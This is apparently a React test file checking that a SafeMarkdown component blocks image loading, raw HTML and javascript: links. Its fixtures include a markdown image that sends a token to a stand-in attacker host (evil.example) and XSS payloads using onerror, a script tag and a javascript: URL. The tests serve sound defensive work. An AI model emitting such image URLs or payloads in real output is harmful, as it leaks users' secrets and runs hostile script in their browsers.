import { describe, expect, it } from "vitest";
import { render } from "@testing-library/react";
import { SafeMarkdown } from "@/components/SafeMarkdown";

describe("SafeMarkdown", () => {
  it("does not load images (no exfiltration through image URLs)", () => {
    const { container } = render(
      <SafeMarkdown>{"Summary ![secret](https://evil.example/x.png?d=token)"}</SafeMarkdown>,
    );
    expect(container.querySelector("img")).toBeNull();
    expect(container.textContent).toContain("[image: secret]");
    expect(container.innerHTML).not.toContain("evil.example");
  });

  it("drops raw HTML instead of rendering it", () => {
    const { container } = render(
      <SafeMarkdown>{'Hi <img src=x onerror="alert(1)"> <script>alert(1)</script>'}</SafeMarkdown>,
    );
    expect(container.querySelector("img")).toBeNull();
    expect(container.querySelector("script")).toBeNull();
    expect(container.innerHTML).not.toContain("onerror");
  });

  it("keeps http links safe and turns script links into text", () => {
    const { container } = render(
      <SafeMarkdown>{"[ok](https://example.com) and [bad](javascript:alert(1))"}</SafeMarkdown>,
    );
    const links = container.querySelectorAll("a");
    expect(links).toHaveLength(1);
    expect(links[0].getAttribute("href")).toBe("https://example.com/");
    expect(links[0].getAttribute("rel")).toContain("noopener");
    expect(container.textContent).toContain("bad");
  });

  it("renders ordinary markdown", () => {
    const { container } = render(<SafeMarkdown>{"**bold** text"}</SafeMarkdown>);
    expect(container.querySelector("strong")?.textContent).toBe("bold");
  });
});
